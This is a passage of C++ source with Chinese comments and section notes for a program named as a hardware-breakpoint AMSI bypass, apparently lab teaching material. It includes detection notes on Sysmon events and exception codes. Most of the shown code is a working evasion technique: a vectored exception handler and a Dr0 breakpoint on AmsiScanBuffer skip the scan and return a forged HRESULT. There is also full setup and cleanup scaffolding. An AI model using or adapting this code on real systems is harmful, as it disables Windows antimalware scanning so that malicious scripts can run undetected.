// parseHexHresult：解析形如 0x80070057 的失败 HRESULT，取值限定 0x80000000–0xFFFFFFFF；失败返回 false。
// 限定最高位为 1 是 HRESULT 的失败语义要求：本卡绝不能把 S_OK 之类成功码写入 Rax。
bool parseHexHresult(const std::string& s, DWORD64& out) {
    if (s.size() < 3 || s.size() > 10 || s[0] != '0' || (s[1] != 'x' && s[1] != 'X')) return false;
    DWORD64 v = 0;
    for (size_t i = 2; i < s.size(); ++i) {
        char c = s[i];
        unsigned d = (c >= '0' && c <= '9') ? static_cast<unsigned>(c - '0') :
                     (c >= 'a' && c <= 'f') ? static_cast<unsigned>(c - 'a' + 10) :
                     (c >= 'A' && c <= 'F') ? static_cast<unsigned>(c - 'A' + 10) : 16;
        if (d > 15) return false;
        v = (v << 4) | d;
    }
    if (v < 0x80000000ULL || v > 0xFFFFFFFFULL) return false;
    out = v;
    return true;
}
// parseArgs：解析命令行并记录显式标记；未知参数、缺值、非十进制重复次数或非枚举级别抛 CardError(1,"E_ARG")。
// 输入 argc/argv；返回只含命令行层的 Options，未显式给出的字段留空，由 loadConfig 按下层补齐。
Options parseArgs(int argc, char** argv) {
    Options o;
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        if (a == "--help") { o.help = true; continue; }
        if (a == "--selftest") { o.selftest = true; continue; }
        if (i + 1 >= argc) throw CardError(1, "E_ARG", "missing value for " + a);
        std::string v = argv[++i];
        if (a == "--config") { o.configPath = v; o.configExplicit = true; }
        else if (a == "--log-level") {
            if (levelOf(v.c_str()) < 0) throw CardError(1, "E_ARG", "invalid --log-level");
            o.logLevel = v; o.hasLogLevel = true;
        } else if (a == "--scan-string") { o.scanString = v; o.hasScanString = true; }
        else if (a == "--hook-function") { o.hookFunction = v; o.hasHookFunction = true; }
        else if (a == "--hooked-hresult") {
            DWORD64 hr = 0;
            if (!parseHexHresult(v, hr)) throw CardError(1, "E_ARG", "invalid --hooked-hresult");
            o.hookedHresultText = v; o.hasHookedHresult = true;
        } else if (a == "--repeat") {
            if (v.empty() || v.size() > 2 || !std::all_of(v.begin(), v.end(),
                [](unsigned char c) { return std::isdigit(c) != 0; }))
                throw CardError(1, "E_ARG", "invalid --repeat value");
            unsigned long n = std::strtoul(v.c_str(), nullptr, 10);
            if (n < 1 || n > kMaxRepeat) throw CardError(1, "E_ARG", "--repeat out of range 1..16");
            o.repeat = static_cast<DWORD>(n);
        } else throw CardError(1, "E_ARG", "unknown option: " + a);
    }
    return o;
}
// readFileBytes：读取配置文件原始字节并限制 ≤1 MiB；显式指定路径不存在返回 false，读取被拒按 E_PERM 抛出。
bool readFileBytes(const std::wstring& path, std::string& out, bool explicitPath) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (explicitPath) throw CardError(1, "E_ARG", "explicit config file not found");
            return false;  // 默认路径不存在时跳过文件层（D02 第 3.2 节）
        }
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 1,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_ARG",
                        "config open failed: " + winErr(e));
    }
    out.clear();
    char buf[4096];
    for (;;) {
        DWORD n = 0;
        if (!ReadFile(h, buf, sizeof(buf), &n, nullptr)) {
            DWORD e = GetLastError(); CloseHandle(h);
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 1,
                            e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_ARG",
                            "config read failed: " + winErr(e));
        }
        if (n == 0) break;
        if (out.size() + n > kMaxCfgBytes) { CloseHandle(h); throw CardError(3, "E_JSON", "config exceeds 1 MiB"); }
        out.append(buf, n);
    }
    CloseHandle(h);
    return true;
}
// parseJsonFlatObject：解析仅含字符串值的扁平 JSON 对象；BOM、非 UTF-8、重复键、类型不符、尾随内容均抛 E_JSON(3)。
// \uXXXX 只支持 BMP 码点，拒绝未配对代理；调用方只对白名单字段名取值，未知字段忽略。
std::map<std::string, std::string> parseJsonFlatObject(const std::string& raw) {
    if (raw.size() >= 3 && static_cast<unsigned char>(raw[0]) == 0xEF &&
        static_cast<unsigned char>(raw[1]) == 0xBB && static_cast<unsigned char>(raw[2]) == 0xBF)
        throw CardError(3, "E_JSON", "UTF-8 BOM not allowed");
    if (!validUtf8(raw)) throw CardError(3, "E_JSON", "invalid UTF-8");
    auto fail = []() { throw CardError(3, "E_JSON", "malformed JSON config"); };
    size_t i = 0;
    auto ws = [&]() { while (i < raw.size() && (raw[i] == ' ' || raw[i] == '\t' || raw[i] == '\r' || raw[i] == '\n')) ++i; };
    auto hex4 = [&]() -> unsigned {
        if (i + 4 > raw.size()) fail();
        unsigned v = 0;
        for (int k = 0; k < 4; ++k) {
            char c = raw[i++];
            unsigned d = (c >= '0' && c <= '9') ? static_cast<unsigned>(c - '0') :
                         (c >= 'a' && c <= 'f') ? static_cast<unsigned>(c - 'a' + 10) :
                         (c >= 'A' && c <= 'F') ? static_cast<unsigned>(c - 'A' + 10) : 16;
            if (d > 15) fail();
            v = (v << 4) | d;
        }
        return v;
    };
    auto parseString = [&]() -> std::string {
        if (i >= raw.size() || raw[i++] != '"') fail();
        std::string s;
        while (i < raw.size()) {
            unsigned char c = static_cast<unsigned char>(raw[i++]);
            if (c == '"') return s;
            if (c < 0x20) fail();  // 字符串内不允许裸控制字符（RFC 8259）
            if (c != '\\') { s += static_cast<char>(c); continue; }
            if (i >= raw.size()) fail();
            char e = raw[i++];
            if (e == '"' || e == '\\' || e == '/') s += e;
            else if (e == 'b') s += '\b';
            else if (e == 'f') s += '\f';
            else if (e == 'n') s += '\n';
            else if (e == 'r') s += '\r';
            else if (e == 't') s += '\t';
            else if (e == 'u') {
                unsigned cp = hex4();
                if (cp >= 0xD800 && cp <= 0xDFFF) fail();  // 不接受未配对代理
                if (cp < 0x80) s += static_cast<char>(cp);
                else if (cp < 0x800) { s += static_cast<char>(0xC0 | (cp >> 6)); s += static_cast<char>(0x80 | (cp & 0x3F)); }
                else { s += static_cast<char>(0xE0 | (cp >> 12)); s += static_cast<char>(0x80 | ((cp >> 6) & 0x3F)); s += static_cast<char>(0x80 | (cp & 0x3F)); }
            } else fail();
        }
        fail();
        return {};
    };
    std::map<std::string, std::string> kv;
    ws();
    if (i >= raw.size() || raw[i++] != '{') fail();
    ws();
    if (i < raw.size() && raw[i] == '}') { ++i; ws(); if (i != raw.size()) fail(); return kv; }
    for (;;) {
        ws();
        std::string key = parseString();
        ws();
        if (i >= raw.size() || raw[i++] != ':') fail();  // 本卡字段均为字符串，不接受数字/布尔/嵌套值
        ws();
        std::string val = parseString();
        if (!kv.emplace(key, val).second) fail();  // 重复键按 E_JSON 拒绝
        ws();
        if (i >= raw.size()) fail();
        if (raw[i] == '}') { ++i; break; }
        if (raw[i] != ',') fail();
        ++i;
    }
    ws();
    if (i != raw.size()) fail();  // 拒绝尾随内容
    return kv;
}
```
条件：见卡头前提；本段另需配置文件为 UTF-8 无 BOM 且所有值为字符串；显式 `--config` 路径不存在退出 1，JSON 语法层失败退出 3（`E_JSON`）。
检测/噪声：无独立行为，随主流程读取可选配置文件；`config.unknown` 只记未知字段计数，不打印字段名与值。

### 4. 四层配置合并与取值校验

本段实现 `loadConfig`：按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏」合并四项配置，记录未知字段计数，然后统一校验日志级别、扫描串长度与 UTF-8、`<HOOK_FUNCTION>` 白名单与 `<HOOKED_HRESULT>` 失败码范围；任何校验失败按 D02 退出码抛出 `CardError`。

```cpp
// 硬件断点AMSI绕过.cpp 第 4/10 段：四层配置合并与取值校验
// envOr：读取环境变量 CSKF_<FIELD>；未设置或空串视为未提供，不覆盖下层取值（D02 第 2.1 节）。
std::string envOr(const char* name) {
    const char* v = std::getenv(name);
    return (v && *v) ? std::string(v) : std::string();
}
// pick：按「命令行 > 环境变量 > JSON 字段 > 编译期默认宏」返回单项最终值，不修改任何入参。
std::string pick(bool hasCli, const std::string& cli, const char* envName,
                 const std::map<std::string, std::string>& kv, const char* key,
                 const char* macroDefault) {
    if (hasCli) return cli;
    std::string e = envOr(envName);
    if (!e.empty()) return e;
    auto it = kv.find(key);
    if (it != kv.end()) return it->second;
    return macroDefault;
}
// loadConfig：合并四层配置、设置 g_logLevel 并校验最终取值；结果回填 Options。
// 输入：parseArgs 得到的命令行层 Options；失败按 E_ARG(1)/E_JSON(3)/E_PERM(4)/E_VERIFY(3) 抛出 CardError。
std::string loadConfig(Options& o) {
    std::string envPath = envOr("CSKF_CONFIG");
    std::wstring cfgPath = utf8ToWide(o.configExplicit ? o.configPath :
        (envPath.empty() ? CSKF_CONFIG_DEFAULT : envPath));
    if (cfgPath.empty()) throw CardError(1, "E_ARG", "invalid config path encoding");
    emitLog(0, "config.load", 0, "config load start");
    std::map<std::string, std::string> kv;
    std::string raw;
    if (readFileBytes(cfgPath, raw, o.configExplicit)) {
        kv = parseJsonFlatObject(raw);
        size_t unknown = 0;
        for (const auto& item : kv) {
            if (item.first != "log_level" && item.first != "scan_string" &&
                item.first != "hook_function" && item.first != "hooked_hresult") ++unknown;
        }
        if (unknown) emitLog(2, "config.unknown", 0, "ignored " +
                             std::to_string(unknown) + " unknown JSON field(s)");
    }
    o.logLevel = pick(o.hasLogLevel, o.logLevel, "CSKF_LOG_LEVEL", kv, "log_level", CSKF_LOG_LEVEL_DEFAULT);
    o.scanString = pick(o.hasScanString, o.scanString, "CSKF_SCAN_STRING", kv, "scan_string", CSKF_SCAN_STRING_DEFAULT);
    o.hookFunction = pick(o.hasHookFunction, o.hookFunction, "CSKF_HOOK_FUNCTION", kv, "hook_function", CSKF_HOOK_FUNCTION_DEFAULT);
    o.hookedHresultText = pick(o.hasHookedHresult, o.hookedHresultText, "CSKF_HOOKED_HRESULT", kv, "hooked_hresult", CSKF_HOOKED_HRESULT_DEFAULT);
    // 先校验日志级别再赋给 g_logLevel，确保后续告警按正确阈值过滤
    int lvl = levelOf(o.logLevel.c_str());
    if (lvl < 0) throw CardError(1, "E_ARG", "invalid merged log_level");
    g_logLevel = lvl;
    // 扫描串：UTF-8 合法、1..4096 字节、不含 NUL；只作无害探针，不接受真实脚本内容
    if (o.scanString.empty() || o.scanString.size() > kMaxScanBytes ||
        !validUtf8(o.scanString) || o.scanString.find('\0') != std::string::npos)
        throw CardError(1, "E_ARG", "invalid <SCAN_STRING> length or encoding");
    // 导出白名单：Dr0 只指向两个 AMSI 扫描导出，避免被配置成任意函数地址
    if (o.hookFunction != "AmsiScanBuffer" && o.hookFunction != "AmsiScanString")
        throw CardError(1, "E_ARG", "<HOOK_FUNCTION> must be AmsiScanBuffer or AmsiScanString");
    DWORD64 hr = 0;
    if (!parseHexHresult(o.hookedHresultText, hr))
        throw CardError(1, "E_ARG", "<HOOKED_HRESULT> must be a failure HRESULT 0x80000000..0xFFFFFFFF");
    emitLog(1, "config.loaded", 0, "config loaded: log_level=" + o.logLevel +
            " selftest=" + (o.selftest ? "1" : "0") + " hook=" + o.hookFunction +
            " repeat=" + std::to_string(o.repeat));
    return o.logLevel;
}
```
条件：见卡头前提；本段另需配置值满足 D02 字段类型约束，环境变量采用 `CSKF_` 前缀。
检测/噪声：无独立行为，随主流程产生 `config.load`/`config.loaded`/`config.unknown` 日志；不打印配置字段值。

### 5. 用法输出与线程调试寄存器只读预检

本段给出 `usage`（打印选项与占位符说明）以及 `readDebugContext`/`inspectDebugRegisters`：用 `CONTEXT_DEBUG_REGISTERS` 只读获取当前线程 Dr0–Dr7，若任一断点寄存器或 `Dr7` 非零即判定被调试器或其他硬件断点占用，按 `E_VERIFY`（退出 3）拒绝，不覆盖他人状态；武装前的 `ArmGuard` 还会再做一次同样检查以应对并发附着调试器的情况。

```cpp
// 硬件断点AMSI绕过.cpp 第 5/10 段：用法输出与线程调试寄存器只读预检
// usage：向 stdout 打印选项与占位符说明；不读取配置、不查询模块或线程状态。
void usage() {
    std::printf(
        "硬件断点 AMSI 绕过教学程序 (R-C2X-194, 仅自有隔离靶场进程)\n"
        "用法: 硬件断点AMSI绕过.exe [--config <file>] [--log-level <DEBUG|INFO|WARN|ERROR>]\n"
        "       [--scan-string <text>] [--hook-function <AmsiScanBuffer|AmsiScanString>]\n"
        "       [--hooked-hresult <0x80000000..0xFFFFFFFF>] [--repeat <1..16>] [--selftest] [--help]\n"
        "四层优先级: 命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏\n"
        "默认: scan_string=cskf-lab-amsi-probe hook_function=AmsiScanBuffer hooked_hresult=0x80070057\n"
        "安全边界: 仅当前线程；先注册 VEH 再写 Dr0/Dr7；结束先清 Dr0/Dr7 再移除 VEH。\n");
}
// readDebugContext：只读查询当前线程调试寄存器；CONTEXT_DEBUG_REGISTERS 在 x64 下为
// CONTEXT_AMD64(0x00100000) | 0x00000010，调用 NtGetContextThread 填充 Dr0–Dr7。
// 失败按 ERROR_ACCESS_DENIED -> E_PERM(4)、其他 -> E_INTERNAL(2) 抛出 CardError。
CONTEXT readDebugContext() {
    CONTEXT ctx{};
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (!GetThreadContext(GetCurrentThread(), &ctx)) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "GetThreadContext(DEBUG_REGISTERS) failed: " + winErr(e));
    }
    return ctx;
}
// inspectDebugRegisters：核对 Dr0–Dr3 与 Dr7 全为零，避免覆盖调试器或已有硬件断点；
// 返回只读 CONTEXT 供自检摘要使用；占用时记录 dr.occupied 并抛 CardError(3,"E_VERIFY")。
CONTEXT inspectDebugRegisters() {
    CONTEXT ctx = readDebugContext();
    bool occupied = (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3 || ctx.Dr7);
    emitLog(1, "dr.preflight", occupied ? 3 : 0, "Dr0=" + hex64(ctx.Dr0) +
            " Dr1=" + hex64(ctx.Dr1) + " Dr2=" + hex64(ctx.Dr2) +
            " Dr3=" + hex64(ctx.Dr3) + " Dr6=" + hex64(ctx.Dr6) +
            " Dr7=" + hex64(ctx.Dr7));
    if (occupied) {
        emitLog(3, "dr.occupied", 3, "debug registers in use by debugger or another HWBP");
        throw CardError(3, "E_VERIFY", "debug registers are occupied; refusing to overwrite");
    }
    return ctx;
}
```
条件：见卡头前提；本段只读查询当前线程 `CONTEXT_DEBUG_REGISTERS`，不调用 `SetThreadContext`；`GetThreadContext` 被拒退出 4（`E_PERM`），Dr0–Dr7 非零退出 3（`E_VERIFY`）。
检测/噪声：`GetThreadContext` 带调试寄存器标志会经 `ntdll!NtGetContextThread` 下发；`dr.preflight` 只记寄存器零/非零状态与十六进制值，不含绝对指针或扫描串内容。

### 6. amsi.dll 路径校验与导出解析

本段实现 `isSystem32AmsiPath`、`ModuleGuard` 与 `resolveExport`：用 `LoadLibraryW(L"amsi.dll")` 加载系统 DLL，核对 `GetModuleFileNameW` 实际路径等于 `GetSystemDirectoryW` 下的 `amsi.dll`（防 DLL 搜索顺序劫持），再核对 `VirtualQuery` 的 `MEM_IMAGE` 与可执行保护，最后用 `GetProcAddress` 解析 `<HOOK_FUNCTION>` 并返回地址、RVA 与模块路径。

```cpp
// 硬件断点AMSI绕过.cpp 第 6/10 段：amsi.dll 路径校验与导出解析
// ExportInfo：模块句柄、导出入口地址、相对模块基址的 RVA 与模块路径；RVA 用于日志，避免输出绝对地址。
struct ExportInfo {
    HMODULE hModule = nullptr;
    PVOID addr = nullptr;
    DWORD64 rva = 0;
    std::wstring path;
};
// ModuleGuard：拥有 LoadLibraryW 返回的模块句柄，析构自动 FreeLibrary；release 交出所有权。
struct ModuleGuard {
    HMODULE m = nullptr;
    explicit ModuleGuard(HMODULE h = nullptr) : m(h) {}
    ~ModuleGuard() { if (m) FreeLibrary(m); }
    ModuleGuard(const ModuleGuard&) = delete;
    ModuleGuard& operator=(const ModuleGuard&) = delete;
    HMODULE release() { HMODULE h = m; m = nullptr; return h; }
};
// isSystem32AmsiPath：要求实际加载路径与 GetSystemDirectoryW()\amsi.dll 大小写不敏感完全一致。
// 拒绝从当前目录或 PATH 中劫持的同名 DLL；PowerShell 7.x 的 DllImportSearchPaths(System32) 是同类加固。
bool isSystem32AmsiPath(const std::wstring& path) {
    wchar_t sysDir[MAX_PATH]{};
    UINT n = GetSystemDirectoryW(sysDir, MAX_PATH);
    if (n == 0 || n >= MAX_PATH) return false;
    std::wstring expected = std::wstring(sysDir) + L"\\amsi.dll";
    return _wcsicmp(path.c_str(), expected.c_str()) == 0;
}
// resolveExport：加载并校验 System32\amsi.dll，解析 hookFunction 导出；任一步失败抛 CardError 并释放已加载模块。
// loadIfNeeded=true 用 LoadLibraryW（正式路径），false 用 GetModuleHandleW（只读自检，不加载新模块）。
ExportInfo resolveExport(bool loadIfNeeded, const std::string& hookFunction) {
    HMODULE h = loadIfNeeded ? LoadLibraryW(L"amsi.dll") : GetModuleHandleW(L"amsi.dll");
    if (!h) {
        DWORD e = GetLastError();
        emitLog(2, "module.reject", 3, "amsi.dll unresolved");
        throw CardError(3, "E_VERIFY", "amsi.dll not available: " + winErr(e));
    }
    ModuleGuard own(h);  // 异常路径自动释放；成功路径由调用方接管
    wchar_t pathBuf[MAX_PATH]{};
    DWORD n = GetModuleFileNameW(h, pathBuf, MAX_PATH);
    if (n == 0 || n >= MAX_PATH) throw CardError(3, "E_VERIFY", "GetModuleFileNameW failed");
    std::wstring path(pathBuf, n);
    if (!isSystem32AmsiPath(path)) {
        emitLog(3, "module.reject", 3, "amsi.dll not loaded from System32");
        throw CardError(3, "E_VERIFY", "amsi.dll must be loaded from System32");
    }
    emitLog(1, "module.loaded", 0, "System32 amsi.dll path verified",
            nullptr, static_cast<int>(path.size() * sizeof(wchar_t)));
    FARPROC addr = GetProcAddress(h, hookFunction.c_str());
    if (!addr) {
        emitLog(3, "export.resolved", 3, hookFunction + " not found");
        throw CardError(3, "E_VERIFY", "GetProcAddress failed for " + hookFunction);
    }
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQuery(addr, &mbi, sizeof(mbi)) != sizeof(mbi) ||
        mbi.Type != MEM_IMAGE || mbi.AllocationBase != reinterpret_cast<PVOID>(h) ||
        !(mbi.Protect & (PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE |
                         PAGE_EXECUTE_WRITECOPY | PAGE_EXECUTE)))
        throw CardError(3, "E_VERIFY", "hook address is not in an executable image section");
    ExportInfo info;
    info.hModule = loadIfNeeded ? own.release() : nullptr;  // GetModuleHandleW 不增加引用计数
    info.addr = reinterpret_cast<PVOID>(addr);
    info.rva = reinterpret_cast<DWORD64>(addr) - reinterpret_cast<DWORD64>(mbi.AllocationBase);
    info.path = path;
    emitLog(1, "export.resolved", 0, hookFunction + " from System32 amsi.dll rva=" +
            hex64(info.rva), nullptr, static_cast<int>(path.size() * sizeof(wchar_t)));
    return info;
}
```
条件：见卡头前提；`System32\amsi.dll` 不可用时退出 3（`E_VERIFY`）；`--selftest` 传 `loadIfNeeded=false`，不加载新模块。
检测/噪声：`LoadLibraryW` 可能触发 Sysmon 7（`ImageLoad`，`ImageLoaded` 为 `\System32\amsi.dll`），`GetProcAddress` 与 `VirtualQuery` 不产生通用 Sysmon 事件；日志只记 RVA 与路径字符数，不输出绝对地址。

### 7. VEH 异常处理程序与锁自由诊断

本段实现 `VehHandler` 与 `emitVehDiagnostics`：仅处理 `EXCEPTION_SINGLE_STEP` 中属于 `g_armedTid` 线程、命中 `g_targetAddr` 且 `ExceptionInformation[0]==0`（Dr0）的异常；校验 `ContextFlags` 与 `[Rsp]` 栈范围后完成「读返回地址 → `Rsp += 8` → `Rax = <HOOKED_HRESULT>` → `Rip = 返回地址`」并返回 `EXCEPTION_CONTINUE_EXECUTION`。所有拒绝分支只递增锁自由计数并返回 `EXCEPTION_CONTINUE_SEARCH`，由主线程在探针返回后汇总日志。

```cpp
// 硬件断点AMSI绕过.cpp 第 7/10 段：VEH 异常处理程序与锁自由诊断
// VehHandler：进程级 VEH，只劫持本线程 Dr0 命中目标函数入口的单步异常；返回 EXCEPTION_CONTINUE_EXECUTION(-1)
// 表示已修正上下文并继续执行，其余异常返回 EXCEPTION_CONTINUE_SEARCH(0)，未被其他处理者接管则进程崩溃。
// 约束：VEH 运行在异常分发路径上，禁止分配内存、持有 CRT 锁、调用 std::string/fprintf 或写日志。
static LONG CALLBACK VehHandler(PEXCEPTION_POINTERS info) {
    if (!info || !info->ExceptionRecord || !info->ContextRecord)
        return EXCEPTION_CONTINUE_SEARCH;
    PEXCEPTION_RECORD rec = info->ExceptionRecord;
    PCONTEXT ctx = info->ContextRecord;
    if (rec->ExceptionCode != EXCEPTION_SINGLE_STEP) return EXCEPTION_CONTINUE_SEARCH;  // 0x80000004
    // VEH 已移除或尚未武装时不得改写上下文，避免篡改无关单步异常
    if (!InterlockedCompareExchange(&g_vehInstalled, 0, 0)) return EXCEPTION_CONTINUE_SEARCH;
    // 调试寄存器是每线程状态：其他线程不会有 Dr0 命中，即使进入 VEH 也原样放行
    if (static_cast<DWORD>(InterlockedCompareExchange(&g_armedTid, 0, 0)) != GetCurrentThreadId()) {
        InterlockedIncrement(&g_vehWrongThread);
        return EXCEPTION_CONTINUE_SEARCH;
    }
    // 只处理 Dr0 命中在目标入口的异常；ExceptionAddress 是触发 #DB 的指令地址
    if (rec->ExceptionAddress != g_targetAddr) {
        InterlockedIncrement(&g_vehWrongAddr);
        return EXCEPTION_CONTINUE_SEARCH;
    }
    // 硬件断点异常在 ExceptionInformation[0] 报告命中的调试寄存器编号（Dr0 = 0）
    if (rec->NumberParameters > 0 && rec->ExceptionInformation[0] != 0) {
        InterlockedIncrement(&g_vehWrongDr);
        return EXCEPTION_CONTINUE_SEARCH;
    }
    // 内核为 VEH 提供完整 CONTEXT；缺少 CONTROL/INTEGER 位时不能安全读写 Rsp/Rax/Rip
    constexpr DWORD kNeed = CONTEXT_CONTROL | CONTEXT_INTEGER;
    if ((ctx->ContextFlags & kNeed) != kNeed) {
        InterlockedIncrement(&g_vehBadFlags);
        return EXCEPTION_CONTINUE_SEARCH;
    }
    if (ctx->Rip != reinterpret_cast<DWORD64>(g_targetAddr)) {
        InterlockedIncrement(&g_vehWrongAddr);
        return EXCEPTION_CONTINUE_SEARCH;
    }
    // 命中预算用 CAS 判断，防止重复扫描引发异常风暴时无限接管
    if (InterlockedCompareExchange(&g_vehHits, kMaxVehHits, kMaxVehHits) >= kMaxVehHits) {
        InterlockedIncrement(&g_vehBudget);
        return EXCEPTION_CONTINUE_SEARCH;
    }
    // x64 call 把 8 字节返回地址压入 [Rsp]；先确认 Rsp 在当前线程栈范围内再解引用
    if (ctx->Rsp < g_stackLow || ctx->Rsp > g_stackHigh - sizeof(ULONG_PTR)) {
        InterlockedIncrement(&g_vehBadStack);
        return EXCEPTION_CONTINUE_SEARCH;
    }
    ULONG_PTR retAddr = *reinterpret_cast<const ULONG_PTR*>(ctx->Rsp);
    // 返回地址须落在合法用户态区间，防止跳入内核地址或空指针导致二次崩溃
    if (retAddr < 0x10000ULL || retAddr > kUserAddrMax) {
        InterlockedIncrement(&g_vehBadStack);
        return EXCEPTION_CONTINUE_SEARCH;
    }
    // 弹出方向：Rsp += 8（x64 调用方清栈）；Rax 写入失败 HRESULT；Rip 直接回到调用方
    ctx->Rsp += sizeof(ULONG_PTR);
    ctx->Rax = g_hookedHresult;
    ctx->Rip = static_cast<DWORD64>(retAddr);
    // Dr0/Dr7 保持武装，后续同一线程再次调用被拦截函数仍会命中；不写 *result、不改 amsi.dll 字节
    InterlockedIncrement(&g_vehHits);
    return EXCEPTION_CONTINUE_EXECUTION;
}
// emitVehDiagnostics：主线程在探针结束后读取锁自由计数并输出 veh.hit 日志；拒绝计数非零时按 E_VERIFY 抛出。
// 输入 expectedHits 为本次重复调用次数；返回成功处理的命中次数，供调用方核对。
LONG emitVehDiagnostics(LONG expectedHits) {
    LONG hits = InterlockedCompareExchange(&g_vehHits, 0, 0);
    LONG rejected = InterlockedCompareExchange(&g_vehWrongThread, 0, 0) +
                    InterlockedCompareExchange(&g_vehWrongAddr, 0, 0) +
                    InterlockedCompareExchange(&g_vehWrongDr, 0, 0) +
                    InterlockedCompareExchange(&g_vehBadFlags, 0, 0) +
                    InterlockedCompareExchange(&g_vehBadStack, 0, 0) +
                    InterlockedCompareExchange(&g_vehBudget, 0, 0);
    emitLog(1, "veh.hit", rejected ? 3 : 0, "veh handled " + std::to_string(hits) +
            " single-step hit(s): Rsp+=8 Rax=" + hex64(g_hookedHresult) +
            " Rip=return address; rejected=" + std::to_string(rejected));
    if (rejected || hits != expectedHits)
        throw CardError(3, "E_VERIFY", "VEH declined or missed expected single-step hits");
    return hits;
}
```
条件：见卡头前提；VEH 须只在此前完成 `GetCurrentThreadStackLimits` 与 `AddVectoredExceptionHandler(1, ...)` 的情况下安装；命中次数超过 64 或条件不符时返回 `EXCEPTION_CONTINUE_SEARCH`，未捕获会触发崩溃分支。
检测/噪声：每次命中产生一次 `EXCEPTION_SINGLE_STEP`（`0x80000004`），`ExceptionAddress` 等于 `amsi.dll` 的 `AmsiScanBuffer` 入口、`ExceptionInformation[0]=0`，经 `ntdll!KiUserExceptionDispatcher` 分发；`veh.hit` 只记命中与拒绝计数，不输出返回地址。

### 8. ArmGuard 武装与清理守卫

本段实现 `ArmGuard`：按「先 `AddVectoredExceptionHandler(1, VehHandler)` → 二次预检 Dr0–Dr7 → 设 `Dr0=目标地址`、`Dr7=0x1`、`Dr6=0` → `SetThreadContext`」武装当前线程；`disarm` 按相反顺序「清 `Dr0/Dr6/Dr7` 并 `SetThreadContext` → `RemoveVectoredExceptionHandler`」回滚，析构兜底保证异常路径也不会留下无 VEH 承接的硬件断点。

```cpp
// 硬件断点AMSI绕过.cpp 第 8/10 段：ArmGuard 武装与清理守卫
// ArmGuard：以 RAII 管理 VEH 注册与当前线程 Dr0/Dr7 状态；析构调用 disarm 兜底，禁止拷贝。
class ArmGuard {
public:
    ArmGuard() = default;
    ~ArmGuard() { if (m_armed || m_veh) disarm(); }
    ArmGuard(const ArmGuard&) = delete;
    ArmGuard& operator=(const ArmGuard&) = delete;
    // arm：安装 VEH 并武装当前线程 Dr0；输入目标入口、失败 HRESULT、被武装线程 ID。
    // 失败时先 disarm 清理已安装的 VEH，再按权限/状态/内部错误抛出 CardError。
    void arm(PVOID target, DWORD64 hookedHresult, DWORD tid) {
        g_targetAddr = target;
        g_hookedHresult = hookedHresult;
        InterlockedExchange(&g_armedTid, static_cast<LONG>(tid));
        GetCurrentThreadStackLimits(&g_stackLow, &g_stackHigh);  // VEH 读取 [Rsp] 前的栈界缓存
        InterlockedExchange(&g_vehInstalled, 1);
        m_veh = AddVectoredExceptionHandler(1, &VehHandler);  // First=1：插入 VEH 链首
        if (!m_veh) {
            InterlockedExchange(&g_vehInstalled, 0);
            throw CardError(2, "E_INTERNAL", "AddVectoredExceptionHandler failed");
        }
        emitLog(1, "veh.installed", 0, "first handler in VEH chain");
        CONTEXT ctx = readDebugContext();  // 武装前二次核对，防止预检后调试器附着
        if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3 || ctx.Dr7) {
            disarm();
            throw CardError(3, "E_VERIFY", "debug registers became occupied before arming");
        }
        // Dr0=被拦截函数入口；Dr7=0x1 为本地执行断点；Dr6=0 清除上一次断点粘性状态位。
        ctx.Dr0 = reinterpret_cast<DWORD64>(target);
        ctx.Dr6 = 0;
        ctx.Dr7 = kDr7ExecL0;
        if (!SetThreadContext(GetCurrentThread(), &ctx)) {
            DWORD e = GetLastError();
            disarm();
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                            e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                            "SetThreadContext(arm) failed: " + winErr(e));
        }
        m_armed = true;
        emitLog(1, "arm.ok", 0, "Dr0 armed at hook entry; Dr7=0x1; VEH installed first");
    }
    // disarm：先清 Dr0/Dr6/Dr7 并 SetThreadContext，再移除 VEH；返回是否全部清理成功。
    // 顺序不可颠倒：若先移除 VEH 而 Dr0 仍有效，下一次调用被拦截函数即触发未处理单步异常。
    bool disarm() {
        bool ok = true;
        if (m_armed) {
            CONTEXT ctx{};
            ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
            if (!GetThreadContext(GetCurrentThread(), &ctx)) ok = false;
            else {
                ctx.Dr0 = 0; ctx.Dr6 = 0; ctx.Dr7 = 0;
                if (!SetThreadContext(GetCurrentThread(), &ctx)) ok = false;
            }
        }
        InterlockedExchange(&g_vehInstalled, 0);
        if (m_veh) {
            ULONG removed = RemoveVectoredExceptionHandler(m_veh);
            m_veh = nullptr;
            emitLog(removed ? 1 : 2, "veh.removed", removed ? 0 : 2,
                    removed ? "VEH removed after debug registers cleared" :
                              "RemoveVectoredExceptionHandler failed");
            if (!removed) ok = false;
        }
        m_armed = false;
        emitLog(ok ? 1 : 3, ok ? "disarm.ok" : "disarm.failed", ok ? 0 : 4,
                ok ? "Dr0/Dr7 cleared; no hardware breakpoint left" :
                     "disarm incomplete: terminate own lab process or restore VM snapshot");
        return ok;
    }
    bool armed() const { return m_armed; }  // 供调用方在显式 disarm 后核对状态
private:
    bool m_armed = false;   // true 表示 Dr0/Dr7 已武装，需要清除
    PVOID m_veh = nullptr;  // AddVectoredExceptionHandler 返回的句柄
};
```
